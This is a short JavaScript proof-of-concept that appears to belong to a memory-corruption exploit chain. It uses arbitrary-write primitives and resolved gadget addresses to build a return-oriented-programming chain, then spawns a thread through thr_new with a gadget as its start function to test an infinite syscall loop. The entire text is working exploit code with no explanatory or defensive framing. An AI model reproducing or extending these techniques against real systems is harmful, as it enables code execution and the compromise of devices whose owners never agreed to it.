// Validate the gadget-start infinite ROP loop in isolation.
// Thread: start_func=pop_rax (consumes sentinel), then loops getpid.
// Main: thr_new -> sleep -> errno. No socket, no leave, no UAF.
function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const st=m(0x800),ct=m(8),pt=m(8),tl=m(0x40),ts=m(0x10);
  w(ts,0);w(ts+8,50000000);
  const H=st+0x400;let i=0;const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
  pr(t.pop_rax,20);pr(t.pop_rdi,0);pr(t.pop_rsi,0);pr(t.pop_rdx,0);pr(t.pop_rcx,0);pr(t.pop_r8,0);pr(t.pop_r9,0);
  e(t.syscall_wrapper);e(t.pop_rsp);e(H);
  const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);
  globalThis.PROBE_OUTPUTS=[{tag:'ctid',addr:ct,length:8},{tag:'ptid',addr:pt,length:8},{tag:'chain',addr:H,length:0x40}];
  return [
    {address:b+0x1d470,args:[p,0x68],tag:'thr'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
